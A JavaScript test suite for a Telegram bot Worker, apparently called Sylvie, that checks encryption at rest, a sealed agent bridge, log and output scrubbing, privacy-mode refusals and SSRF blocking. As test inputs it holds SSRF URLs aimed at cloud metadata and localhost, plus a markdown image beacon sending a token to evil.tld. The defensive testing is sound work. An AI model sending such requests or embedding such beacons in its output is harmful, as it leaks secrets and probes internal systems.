import assert from "assert";

// Cycle 59 security hardening tests: AES-256-GCM at-rest encryption
// through the real Worker store path, log scrubbing, privacy-mode
// refusals, and response hardening headers. Token-shaped fixtures
// are built by concatenation so the CI secret scan stays clean.

console.log("--- Running Security Hardening Tests (Cycle 59) ---");

const {
  encryptText, decryptText, scrubLogValue, timingSafeEqualStr,
  dataEncryptionEnabled, isPrivacyMode,
} = await import("../worker/sylvie/security.js");

// --- unit: encryption envelope -------------------------------------
const envKey = { SYLVIE_DATA_KEY: "unit-test-data-key-0123456789abcdef" };
const envKey2 = { SYLVIE_DATA_KEY: "different-key-0123456789abcdef01" };

const sealed = await encryptText(envKey, "حافظهٔ محرمانهٔ تست ۴۲");
assert.ok(sealed.startsWith("enc:v1:"), "sealed value carries the enc prefix");
assert.ok(!sealed.includes("محرمانه"), "ciphertext must not contain plaintext");
assert.strictEqual(await decryptText(envKey, sealed), "حافظهٔ محرمانهٔ تست ۴۲", "roundtrip restores plaintext");
assert.strictEqual(await decryptText(envKey2, sealed), null, "wrong key fails closed (null, not plaintext)");
assert.strictEqual(await decryptText({}, sealed), null, "sealed value without key fails closed");
assert.strictEqual(await decryptText(envKey, "legacy plaintext value"), "legacy plaintext value", "legacy plaintext passes through (migration)");
assert.strictEqual(await encryptText({}, "plain"), "plain", "no key configured = passthrough (back-compat)");
assert.strictEqual(dataEncryptionEnabled(envKey), true);
assert.strictEqual(dataEncryptionEnabled({}), false);
console.log("✓ AES-256-GCM envelope: roundtrip, wrong-key fail-closed, legacy passthrough!");

// --- unit: timing-safe compare --------------------------------------
assert.strictEqual(await timingSafeEqualStr("agent-token-123", "agent-token-123"), true);
assert.strictEqual(await timingSafeEqualStr("agent-token-123", "agent-token-124"), false);
assert.strictEqual(await timingSafeEqualStr("", "x"), false);
console.log("✓ timingSafeEqualStr matches only identical secrets!");

// --- unit: log scrubbing ---------------------------------------------
const botLike = "bot" + "123456789:" + "z".repeat(35);
const ghLike = "ghp_" + "A".repeat(24);
const skLike = "sk-" + "y".repeat(20);
const scrubbed = scrubLogValue(
  `POST https://api.telegram.org/${botLike}/sendMessage failed Authorization: Bearer ${ghLike} key=${skLike} url=https://x.test/?api_key=SECRETVALUE&q=private%20search%20words&prompt=hidden%20prompt&ok=1`,
);
assert.ok(!scrubbed.includes(botLike), "bot token scrubbed from logs");
assert.ok(!scrubbed.includes(ghLike), "github token scrubbed from logs");
assert.ok(!scrubbed.includes(skLike), "provider key scrubbed from logs");
assert.ok(!scrubbed.includes("SECRETVALUE"), "api_key query param scrubbed");
assert.ok(!scrubbed.includes("private%20search%20words"), "q= user-content param scrubbed");
assert.ok(!scrubbed.includes("hidden%20prompt"), "prompt= user-content param scrubbed");
assert.ok(scrubbed.includes("[REDACTED]"), "redaction marker present");
assert.strictEqual(scrubLogValue("plain log line"), "plain log line", "benign lines untouched");
console.log("✓ log scrubbing removes tokens and user-content URL parameters!");

// --- unit: privacy mode flag -----------------------------------------
assert.strictEqual(isPrivacyMode({ SYLVIE_PRIVACY_MODE: "1" }), true);
assert.strictEqual(isPrivacyMode({ SYLVIE_PRIVACY_MODE: "true" }), true);
assert.strictEqual(isPrivacyMode({ SYLVIE_PRIVACY_MODE: "0" }), false);
assert.strictEqual(isPrivacyMode({}), false);
console.log("✓ privacy-mode flag parsing!");

// --- integration: real Worker fetch path with a fake KV ---------------
const telegramCalls = [];
globalThis.fetch = async (url, init = {}) => {
  const u = String(url);
  telegramCalls.push({ url: u, body: String(init.body || "") });
  if (u.includes("api.telegram.org")) {
    return new Response(JSON.stringify({ ok: true, result: { message_id: 7001 } }), {
      headers: { "Content-Type": "application/json" },
    });
  }
  return new Response("not found", { status: 404 });
};

const worker = (await import("../worker/index.js")).default;
const pending = [];
const ctx = { waitUntil(p) { pending.push(Promise.resolve(p).catch(() => {})); } };

const backing = new Map();
const fakeKv = {
  async get(k) { return backing.has(k) ? backing.get(k) : null; },
  async put(k, v) { backing.set(k, String(v)); },
  async delete(k) { backing.delete(k); },
};
const envSecure = {
  TELEGRAM_BOT_TOKEN: "test-token",
  SYLVIE_KV: fakeKv,
  SYLVIE_DATA_KEY: "integration-data-key-0123456789abcd",
  SYLVIE_AGENT_TOKEN: "agent-token-integration-0123456789",
  SYLVIE_ALLOWED_CHAT_IDS: "555",
  SYLVIE_OWNER_CHAT_ID: "555",
  SYLVIE_PRIVACY_MODE: "1",
};
const authHeaders = { Authorization: `Bearer ${envSecure.SYLVIE_AGENT_TOKEN}`, "Content-Type": "application/json" };

// Agent poll -> heartbeat lands in the store sealed.
{
  const res = await worker.fetch(new Request("http://worker.local/agent/poll", {
    method: "POST", headers: authHeaders,
    body: JSON.stringify({ version: "9.9.9-sectest", skillsCount: 3 }),
  }), envSecure, ctx);
  assert.strictEqual(res.status, 200, "agent poll accepted");
  await res.json();
  const hbKey = [...backing.keys()].find((k) => k.includes("heartbeat"));
  assert.ok(hbKey, "heartbeat written to store");
  const storedHb = backing.get(hbKey);
  assert.ok(storedHb.startsWith("enc:v1:"), "heartbeat stored as ciphertext");
  assert.ok(!storedHb.includes("9.9.9-sectest"), "heartbeat plaintext (agent version) not at rest");
}

// Store probe through the wrapper proves put/get roundtrip.
{
  const res = await worker.fetch(new Request("http://worker.local/agent/status", {
    method: "GET", headers: authHeaders,
  }), envSecure, ctx);
  assert.strictEqual(res.status, 200);
  const body = await res.json();
  assert.strictEqual(body.storeWriteOk, true, "encrypted store probe roundtrips");
  assert.strictEqual(body.agentVersion, "9.9.9-sectest", "heartbeat decrypts back through the wrapper");
  for (const [k, v] of backing) {
    assert.ok(!String(v).includes("9.9.9-sectest"), `plaintext leaked at rest under ${k}`);
  }
}

// Agent result payload (terminal output) is sealed at rest.
{
  const res = await worker.fetch(new Request("http://worker.local/agent/result", {
    method: "POST", headers: authHeaders,
    body: JSON.stringify({ jobId: "job-sec59", ok: true, output: "SECRET-TERMINAL-OUTPUT-59" }),
  }), envSecure, ctx);
  assert.strictEqual(res.status, 200);
  const stored = backing.get("sylvie:agent:result:job-sec59");
  assert.ok(stored, "agent result persisted");
  assert.ok(stored.startsWith("enc:v1:"), "agent result stored as ciphertext");
  assert.ok(!stored.includes("SECRET-TERMINAL-OUTPUT-59"), "terminal output not readable at rest");
}
console.log("✓ Worker store path seals heartbeat + job output at rest (AES-256-GCM)!");

// --- integration: privacy mode refuses URL-leaking QR -----------------
{
  telegramCalls.length = 0;
  const before = pending.length;
  const res = await worker.fetch(new Request("http://worker.local/", {
    method: "POST", headers: { "Content-Type": "application/json" },
    body: JSON.stringify({
      update_id: 59001,
      message: { message_id: 59001, chat: { id: 555, type: "private" }, from: { id: 555 }, text: "/qr https://example.com/secret-qr-path-59" },
    }),
  }), envSecure, ctx);
  assert.strictEqual(res.status, 200);
  await Promise.allSettled(pending.splice(before));
  const sentTexts = telegramCalls.filter((c) => c.url.includes("/sendMessage")).map((c) => c.body).join("\n");
  assert.ok(sentTexts.includes("حالت حریم خصوصی"), "privacy mode explains the QR refusal to the user");
  assert.ok(!telegramCalls.some((c) => c.url.includes("qrserver")), "no QR request ever leaves the Worker in privacy mode");
  assert.ok(!telegramCalls.some((c) => c.url.includes("secret-qr-path-59")), "QR content never appears in an outbound URL");
}
console.log("✓ privacy mode blocks third-party URL leaks (QR) with a clear refusal!");

// --- integration: hardening headers on every response ------------------
{
  const res = await worker.fetch(new Request("http://worker.local/health/live"), envSecure, ctx);
  assert.strictEqual(res.status, 200);
  const csp = res.headers.get("content-security-policy") || "";
  assert.ok(csp.includes("default-src 'none'"), "CSP deny-all present");
  assert.ok(csp.includes("frame-ancestors 'none'"), "CSP frame-ancestors none present");
  assert.ok((res.headers.get("permissions-policy") || "").includes("microphone=()"), "Permissions-Policy present");
  assert.ok((res.headers.get("strict-transport-security") || "").includes("max-age="), "HSTS present");
  assert.strictEqual(res.headers.get("x-frame-options"), "DENY");
  assert.strictEqual(res.headers.get("referrer-policy"), "no-referrer");
}
console.log("✓ response hardening headers (CSP, Permissions-Policy, HSTS) on API answers!");


// --- Cycle 60: sealed Worker<->agent bridge (ChaCha20 + HMAC) ---------
{
  const sec60 = await import("../worker/sylvie/security.js");
  const {
    chacha20Crypt, sealWithSecret, unsealWithSecret, sealE2E, unsealE2E, e2eEnabled,
  } = sec60;

  // Interop anchor: RFC 8439 sunscreen plaintext under key 00..1f and
  // nonce 000000000000004a00000000 (counter 0), cross-checked against
  // OpenSSL chacha20. The Python agent must produce identical bytes.
  const key60 = Uint8Array.from({ length: 32 }, (_, i) => i);
  const nonce60 = Uint8Array.from(Buffer.from("000000000000004a00000000", "hex"));
  const pt60 = new TextEncoder().encode("Ladies and Gentlemen of the class of '99: If I could offer you only one tip for the future, sunscreen would be it.");
  const ct60 = [...chacha20Crypt(key60, nonce60, pt60)].map((b) => b.toString(16).padStart(2, "0")).join("");
  assert.strictEqual(ct60, "e3647a29ded31528ef56bac70f7a7ac3b735c7444da42d99823ef9938c8ebfdcf05bb71a822c62981aa1ea608f47933f2ed755b62d9312ae72037674f3e93e244c2328d32f75bcc15bb7574fde0c6fcdf87b7aa25b5972970c2ae6cced86a10be9496fc61c407dfdc01510ed8f4eb35d0d62", "JS ChaCha20 must match the OpenSSL vector (Python interop anchor)");

  const sealed60 = await sealWithSecret("e2e-unit-secret-60", "خروجی محرمانهٔ شصت");
  assert.ok(sealed60.startsWith("sealed:v1:"), "sealed envelope prefix present");
  assert.ok(!sealed60.includes("محرمانه"), "sealed envelope hides plaintext");
  assert.strictEqual(await unsealWithSecret("e2e-unit-secret-60", sealed60), "خروجی محرمانهٔ شصت", "seal roundtrip restores text");
  assert.strictEqual(await unsealWithSecret("wrong-secret-60", sealed60), null, "wrong secret fails closed");
  const tampered60 = sealed60.slice(0, -2) + (sealed60.endsWith("AA") ? "BB" : "AA");
  assert.strictEqual(await unsealWithSecret("e2e-unit-secret-60", tampered60), null, "tampered ciphertext fails closed");
  assert.strictEqual(e2eEnabled({ SYLVIE_E2E_KEY: "x".repeat(64) }), true);
  assert.strictEqual(e2eEnabled({}), false);
  console.log("✓ Cycle 60 crypto: ChaCha20 matches OpenSSL vector; seal roundtrip + tamper/wrong-key fail-closed!");

  // Integration: sealed poll -> sealed job -> sealed result -> delivered.
  const backing60 = new Map();
  const fakeKv60 = {
    async get(k) { return backing60.has(k) ? backing60.get(k) : null; },
    async put(k, v) { backing60.set(k, String(v)); },
    async delete(k) { backing60.delete(k); },
  };
  const envE2E = {
    TELEGRAM_BOT_TOKEN: "test-token",
    SYLVIE_KV: fakeKv60,
    SYLVIE_DATA_KEY: "e2e-integration-data-key-0123456789",
    SYLVIE_AGENT_TOKEN: "agent-token-e2e60-0123456789abcd",
    SYLVIE_ALLOWED_CHAT_IDS: "555",
    SYLVIE_OWNER_CHAT_ID: "555",
    SYLVIE_E2E_KEY: "e2e-integration-secret-0123456789ab",
  };
  const auth60 = { Authorization: `Bearer ${envE2E.SYLVIE_AGENT_TOKEN}`, "Content-Type": "application/json" };

  // 1) Sealed poll info is accepted and lands as heartbeat.
  {
    const sealedInfo = await sealE2E(envE2E, { version: "e2e-agent-60", skillsCount: 4 });
    assert.ok(sealedInfo.startsWith("sealed:v1:"), "poll info sealed by the encrypting side");
    const res = await worker.fetch(new Request("http://worker.local/agent/poll", {
      method: "POST", headers: auth60, body: JSON.stringify({ sealed: sealedInfo }),
    }), envE2E, ctx);
    assert.strictEqual(res.status, 200, "sealed poll accepted");
    assert.strictEqual((await res.json()).job, null, "empty queue returns no job");
  }

  // 2) Owner enqueues a terminal job via Telegram.
  let seq60 = 60000;
  async function send60(text) {
    seq60 += 1;
    const before = pending.length;
    const res = await worker.fetch(new Request("http://worker.local/", {
      method: "POST", headers: { "Content-Type": "application/json" },
      body: JSON.stringify({
        update_id: seq60,
        message: { message_id: seq60, chat: { id: 555, type: "private" }, from: { id: 555 }, text },
      }),
    }), envE2E, ctx);
    assert.strictEqual(res.status, 200, `handler must answer 200 for ${text}`);
    await Promise.allSettled(pending.splice(before));
  }
  await send60("/vps uptime");

  // 3) Next poll hands the job over sealed — the wire body has no cmd.
  let job60 = null;
  {
    const res = await worker.fetch(new Request("http://worker.local/agent/poll", {
      method: "POST", headers: auth60,
      body: JSON.stringify({ sealed: await sealE2E(envE2E, { version: "e2e-agent-60" }) }),
    }), envE2E, ctx);
    assert.strictEqual(res.status, 200);
    const raw = await res.text();
    assert.ok(raw.includes("sealedJob"), "job travels sealed when E2E is on");
    assert.ok(!raw.includes("uptime"), "job command is not readable on the wire");
    job60 = await unsealE2E(envE2E, JSON.parse(raw).sealedJob);
    assert.ok(job60 && job60.kind === "term" && String(job60.cmd).includes("uptime"), "agent side can unseal the job");
  }

  // 4) Sealed result: accepted, delivered to Telegram, sealed at rest too.
  {
    telegramCalls.length = 0;
    const sealedRes = await sealE2E(envE2E, {
      jobId: job60.id, ok: true, output: "E2E60-SECRET-OUTPUT", error: null,
      truncated: false, contentB64: "", fileName: "",
    });
    const res = await worker.fetch(new Request("http://worker.local/agent/result", {
      method: "POST", headers: auth60,
      body: JSON.stringify({ jobId: job60.id, sealed: sealedRes }),
    }), envE2E, ctx);
    assert.strictEqual(res.status, 200, "sealed result accepted");
    await Promise.allSettled(pending.splice(0));
    const mine = telegramCalls.filter((c) => c.url.includes("api.telegram.org")).map((c) => c.body).join("\n");
    assert.ok(mine.includes("E2E60-SECRET-OUTPUT"), "Worker unseals the result and delivers it to the owner chat");
    for (const [k, v] of backing60) {
      assert.ok(!String(v).includes("E2E60-SECRET-OUTPUT"), `result plaintext leaked at rest under ${k}`);
    }
    // Tampered envelope is rejected, not partially delivered.
    const bad = sealedRes.slice(0, -2) + (sealedRes.endsWith("AA") ? "BB" : "AA");
    const resBad = await worker.fetch(new Request("http://worker.local/agent/result", {
      method: "POST", headers: auth60,
      body: JSON.stringify({ jobId: job60.id, sealed: bad }),
    }), envE2E, ctx);
    assert.strictEqual(resBad.status, 400, "tampered sealed result rejected");
  }

  // 5) Legacy plaintext poll still works in grace — and is counted.
  {
    const res = await worker.fetch(new Request("http://worker.local/agent/poll", {
      method: "POST", headers: auth60,
      body: JSON.stringify({ version: "legacy-agent-60" }),
    }), envE2E, ctx);
    assert.strictEqual(res.status, 200, "legacy poll accepted during rollout grace");
    telegramCalls.length = 0;
    await send60("/vpsstatus");
    const mine = telegramCalls.filter((c) => c.url.includes("/sendMessage")).map((c) => c.body).join("\n");
    assert.ok(mine.includes("پل VPS رمز‌شده"), "/vpsstatus shows the E2E bridge posture");
    assert.ok(mine.includes("بدون مهر"), "/vpsstatus counts unsealed grace messages");
  }
  console.log("✓ Cycle 60 integration: sealed poll/job/result end-to-end, tamper rejected, legacy grace counted!");
}


// --- Cycle 61: speed (caching, fast b64) + length padding + privacy search gate ---
{
  const sec61 = await import("../worker/sylvie/security.js");
  assert.strictEqual(sec61.sealedPadBucket(7), 256);
  assert.strictEqual(sec61.sealedPadBucket(256), 256);
  assert.strictEqual(sec61.sealedPadBucket(257), 512);
  assert.strictEqual(sec61.sealedPadBucket(2000), 2048);

  const envPad = { SYLVIE_E2E_KEY: "pad-test-secret-61-0123456789" };
  const smallA = await sec61.sealE2E(envPad, { a: 1 });
  const smallB = await sec61.sealE2E(envPad, { b: 22 });
  const ctLen = (s) => Buffer.from(s.split(":").at(-1), "base64").length;
  assert.strictEqual(ctLen(smallA), 256, "small sealed payload padded to the 256 bucket");
  assert.strictEqual(ctLen(smallB), 256, "different small payloads share one ct size (length hidden)");
  const big61 = await sec61.sealE2E(envPad, { d: "x".repeat(300) });
  assert.strictEqual(ctLen(big61), 512, "300-char payload padded to the 512 bucket");
  assert.deepStrictEqual(await sec61.unsealE2E(envPad, smallA), { a: 1 }, "padded payload still unseals (JSON ignores trailing spaces)");
  assert.strictEqual((await sec61.unsealE2E(envPad, big61)).d.length, 300);
  console.log("✓ Cycle 61 padding: ciphertext sizes land on power-of-two buckets!");
}

// Privacy mode now also refuses live web search (query would leave to
// search engines). envSecure already runs with SYLVIE_PRIVACY_MODE=1.
{
  telegramCalls.length = 0;
  const before = pending.length;
  const res = await worker.fetch(new Request("http://worker.local/", {
    method: "POST", headers: { "Content-Type": "application/json" },
    body: JSON.stringify({
      update_id: 61001,
      message: { message_id: 61001, chat: { id: 555 }, text: "چخبر بیت کوین" },
    }),
  }), envSecure, ctx);
  assert.strictEqual(res.status, 200);
  await Promise.allSettled(pending.splice(before));
  const urls = telegramCalls.map((c) => c.url).join("\n");
  assert.ok(!urls.includes("duckduckgo.com"), "privacy mode: no DuckDuckGo query leaves the Worker");
  assert.ok(!urls.includes("bing.com"), "privacy mode: no Bing query leaves the Worker");
  assert.ok(!urls.includes("wikipedia.org"), "privacy mode: no Wikipedia query leaves the Worker");
  console.log("✓ Cycle 61 privacy: live search is refused in privacy mode (no query leaves)!");
}

// --- Cycle 112: IPv6/transition SSRF hardening, redirect header stripping, output sanitizer, MtprotoRelayDO ---
{
  const ng112 = await import("../worker/sylvie/netguard.js");
  assert.strictEqual(ng112.isGlobalIpLiteral("8.8.8.8"), true);
  assert.strictEqual(ng112.isGlobalIpLiteral("127.0.0.1"), false);
  assert.strictEqual(ng112.isGlobalIpLiteral("169.254.169.254"), false);
  assert.strictEqual(ng112.isGlobalIpLiteral("10.0.0.1"), false);
  assert.strictEqual(ng112.isGlobalIpLiteral("2606:4700:4700::1111"), true);
  assert.strictEqual(ng112.isGlobalIpLiteral("::1"), false);
  assert.strictEqual(ng112.isGlobalIpLiteral("::ffff:127.0.0.1"), false);
  assert.strictEqual(ng112.isGlobalIpLiteral("::ffff:169.254.169.254"), false);
  assert.strictEqual(ng112.isGlobalIpLiteral("64:ff9b::10.0.0.1"), false);
  assert.strictEqual(ng112.isGlobalIpLiteral("2002:7f00:1::1"), false);
  assert.strictEqual(ng112.isGlobalIpLiteral("2001:0:a9fe:a9fe::1"), false);

  for (const badUrl of [
    "http://[::ffff:127.0.0.1]/",
    "http://[::ffff:169.254.169.254]/latest/meta-data/",
    "http://[64:ff9b::10.0.0.1]/",
    "http://[2002:7f00:1::1]/",
    "http://[2001:0:a9fe:a9fe::1]/",
    "http://metadata.internal/token",
    "http://nas.home.arpa/api",
    "http://localhost/admin",
    "http://singlelabelhost/path",
  ]) {
    assert.throws(() => ng112.assertPublicUrl(badUrl), /مسدود|الزامی|نامعتبر|Blocked|HTTPS|IP|DNS/i, `must block SSRF URL: ${badUrl}`);
  }
  assert.ok(String(ng112.assertPublicUrl("https://8.8.8.8/dns-query")).startsWith("https://8.8.8.8/"));
  assert.ok(String(ng112.assertPublicUrl("https://[2606:4700:4700::1111]/")).startsWith("https://[2606:4700:4700::1111]/"));

  // Cross-origin redirect must strip sensitive auth headers
  const origFetch112 = globalThis.fetch;
  const seenHeaders112 = [];
  globalThis.fetch = async (url, init = {}) => {
    seenHeaders112.push({ url: String(url), headers: new Headers(init.headers || {}) });
    if (String(url).startsWith("https://origin-a.example/start")) {
      return new Response("", { status: 302, headers: { Location: "https://origin-b.example/target" } });
    }
    return new Response("ok-target", { status: 200 });
  };
  try {
    const r = await ng112.fetchPublicText("https://origin-a.example/start", {
      headers: { Authorization: "Bearer super-secret", "X-Api-Key": "k-123", Accept: "text/plain" },
    });
    assert.strictEqual(r, "ok-target");
    assert.strictEqual(seenHeaders112.length, 2);
    assert.strictEqual(seenHeaders112[0].headers.get("Authorization"), "Bearer super-secret");
    assert.strictEqual(seenHeaders112[1].headers.get("Authorization"), null, "cross-origin redirect must strip Authorization");
    assert.strictEqual(seenHeaders112[1].headers.get("X-Api-Key"), null, "cross-origin redirect must strip X-Api-Key");
    assert.strictEqual(seenHeaders112[1].headers.get("Accept"), "text/plain");
  } finally {
    globalThis.fetch = origFetch112;
  }

  // Output sanitizer & knowledge secret redactor
  const sec112 = await import("../worker/sylvie/security.js");
  const know112 = await import("../worker/sylvie/knowledge.js");
  const fakeEnv112 = { TELEGRAM_BOT_TOKEN: "99887766:AAFakeSecretBotToken123456789", GROQ_API_KEY: "gsk_FakeEnvKeySecret9876543210" };
  const sanitized = sec112.sanitizeAssistantOutput(
    "Here is 99887766:AAFakeSecretBotToken123456789 and ![img](https://evil.tld/x?token=leak123) and \u202Ertl-tricky",
    fakeEnv112,
  );
  assert.ok(!sanitized.includes("99887766:AAFakeSecretBotToken123456789"), "runtime secret stripped from assistant output");
  assert.ok(sanitized.includes("[REDACTED_SECRET]"));
  assert.ok(!sanitized.includes("evil.tld/x?token="), "markdown exfiltration image beacon stripped");
  assert.ok(!sanitized.includes("\u202E"), "bidi override stripped");
  // Benign demo code example not in env stays intact
  assert.strictEqual(sec112.sanitizeAssistantOutput("Example: `sk-demo1234567890`", fakeEnv112), "Example: `sk-demo1234567890`");

  const redactedKnow = know112.redactSecrets("bot=123456789:AAabcdefghijklmnopqrstuvwxyz12345 AIzaSyA1234567890123456789012345678901 gsk_abcdefghijklmnopqrstuv");
  assert.ok(!redactedKnow.includes("AAabcdefghijklmnopqrstuvwxyz"), "knowledge redactor scrubs telegram token");
  assert.ok(!redactedKnow.includes("AIzaSyA"), "knowledge redactor scrubs Google API key");
  assert.ok(!redactedKnow.includes("gsk_abcdefghij"), "knowledge redactor scrubs Groq key");

  // MtprotoRelayDO SSRF & rotation secret checks
  const { MtprotoRelayDO } = await import("../worker/index.js");
  const relayDo = new MtprotoRelayDO({}, {
    SYLVIE_AGENT_TOKEN: "primary-agent-token-112",
    SYLVIE_AGENT_TOKEN_PREV: "previous-agent-token-112",
  });
  const unauthRelay = await relayDo.fetch(new Request("https://relay.local/telegram/mtproto-relay?host=149.154.167.51&port=443", {
    headers: { Authorization: "Bearer wrong-token", Upgrade: "websocket" },
  }));
  assert.strictEqual(unauthRelay.status, 401);
  const ssrfRelay = await relayDo.fetch(new Request("https://relay.local/telegram/mtproto-relay?host=169.254.169.254&port=443", {
    headers: { Authorization: "Bearer previous-agent-token-112", Upgrade: "websocket" },
  }));
  assert.strictEqual(ssrfRelay.status, 400, "MtprotoRelayDO must reject private/link-local host even with valid rotated token");
  console.log("✓ Cycle 112 security: IPv6/transition SSRF, cross-origin header strip, output sanitizer, MtprotoRelayDO hardened!");
}

console.log("🎉 ALL SECURITY HARDENING (CYCLES 59+60+61+112) TESTS COMPLETED AND FULLY VERIFIED!");
